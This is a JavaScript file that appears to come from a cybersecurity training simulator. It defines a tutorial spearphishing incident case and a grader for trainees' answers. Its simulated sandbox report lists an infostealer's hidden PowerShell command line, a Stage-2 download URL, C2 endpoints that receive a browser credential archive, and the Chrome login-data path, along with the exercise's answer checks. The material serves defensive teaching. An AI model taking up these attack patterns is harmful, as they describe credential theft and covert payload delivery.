            ? 'Submitted domain does not match the confirmed C2 domain. Review the decoded PowerShell script and DNS queries from powershell.exe in LogViewer.'
            : 'Missing. Identify the external domain contacted by powershell.exe in LogViewer / decoded payload.'
        });
      }

      const cleanIp = normalize(draft.c2Ip);
      if (cleanIp === evaluation.c2Ip) {
        items.push({
          label: 'Confirmed C2 IP Address',
          status: 'pass',
          detail: 'Accurate. Matches the resolved C2 server IP observed on ports 443 and 8443.'
        });
      } else if (cleanIp === evaluation.phishingRelayIp) {
        items.push({
          label: 'Confirmed C2 IP Address',
          status: 'warn',
          detail: 'That is the phishing SMTP relay IP from the email headers. Locate the IP address handling the Stage-2 download and outbound telemetry beacons in LogViewer or via `dig`.'
        });
      } else {
        items.push({
          label: 'Confirmed C2 IP Address',
          status: 'miss',
          detail: cleanIp
            ? 'Submitted IP does not match the C2 server. Check outbound Network events from powershell.exe and the dropped executable in LogViewer.'
            : 'Missing. Correlate the C2 domain DNS answer and outbound Network logs to find the C2 IPv4 address.'
        });
      }

      const cleanPayload = normalizePayload(draft.stage2Payload);
      const hasStage2File =
        cleanPayload.includes(evaluation.stage2Filename) ||
        cleanPayload === evaluation.stage2Url ||
        cleanPayload.includes('/stage2/' + evaluation.stage2Filename);

      if (cleanPayload && hasStage2File) {
        const hasFullUrl = cleanPayload.includes(evaluation.c2Domain) && cleanPayload.includes('/stage2/');
        items.push({
          label: 'Decoded Payload / Stage 2 URL',
          status: 'pass',
          detail: hasFullUrl
            ? 'Accurate. Full decoded Stage-2 download URL and executable filename verified.'
            : 'Accurate. Confirmed the decoded Stage-2 executable filename from the PowerShell download cradle.'
        });
      } else {
        items.push({
          label: 'Decoded Payload / Stage 2 URL',
          status: 'miss',
          detail: cleanPayload
            ? 'Does not match the decoded Stage-2 payload URL or binary name. Decode the -EncodedCommand argument in Terminal using `base64 -d`.'
            : 'Missing. Decode the PowerShell -EncodedCommand string from LogViewer in Terminal to retrieve the Stage-2 URL and filename.'
        });
      }

      return items;
    }
  };

  /* ------------------------------------------------------------------------
     Attach to CTIOS.data & Register Case 01
     ------------------------------------------------------------------------ */
  const case01Data = {
    caseId: 'INC-2026-01',
    shortLabel: 'INC-2026-01 — Finance Desk Spearphishing (Tutorial)',
    title: 'Finance Desk Spearphishing & InfoStealer',
    difficulty: 'Tutorial',
    affectedAsset: 'FIN-WKSTN-04 (10.42.14.88 / MERIDIAN\\m.keller)',
    hqLocation: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },
    psEncodedCmd: PS_ENCODED_CMD,
    emails: emails,
    logs: logs,
    osint: {
      virustotal: virustotal,
      whois: whois,
      shodan: shodan,
      shodanAliases: shodanAliases,
      dns: dns,
      geoip: geoip,
      sandbox: {
        'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53': {
          sha256: 'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53',
          filename: 'svc_host.exe',
          threatLabel: 'Infostealer.LummaC2.Win32',
          verdict: 'malicious',
          score: 95,
          fileType: 'Win32 PE Executable',
          size: '412.6 KB',
          environment: 'Windows 11 Enterprise x64 (Detonated 120s)',
          processTree: [
            { depth: 0, name: 'powershell.exe', pid: 7488, cmdline: 'powershell.exe -NoP -NonI -W Hidden -EncodedCommand ...' },
            { depth: 1, name: 'svc_host.exe', pid: 7604, cmdline: 'C:\\Users\\m.keller\\AppData\\Roaming\\Microsoft\\svc_host.exe' }
          ],
          networkActivity: [
            { type: 'HTTPS POST', dest: '91.215.85.142:8443', details: 'POST /gate/telemetry (18.4 KB browser credential archive)' },
            { type: 'HTTPS POST', dest: '91.215.85.142:8443', details: 'POST /gate/ping (heartbeat)' }
          ],
          persistence: [
            { kind: 'Dropped File', path: 'C:\\Users\\m.keller\\AppData\\Roaming\\Microsoft\\svc_host.exe', value: 'Unsigned PE32 binary' }
          ],
          strings: [
            'https://cdn-eu-settlements.top/stage2/svc_host.exe',
            '91.215.85.142:8443',
            '/gate/telemetry',
            '\\Google\\Chrome\\User Data\\Default\\Login Data'
          ]
        }
      }
    },
    teamchat: teamchat,
    evaluation: evaluation
  };

  CTIOS.data = CTIOS.data || {};
  CTIOS.data.normalizeIndicator = normalizeIndicator;
  CTIOS.data.case01 = case01Data;
  if (typeof CTIOS.registerCase === 'function') {
    CTIOS.registerCase(case01Data);
  }
})(window);
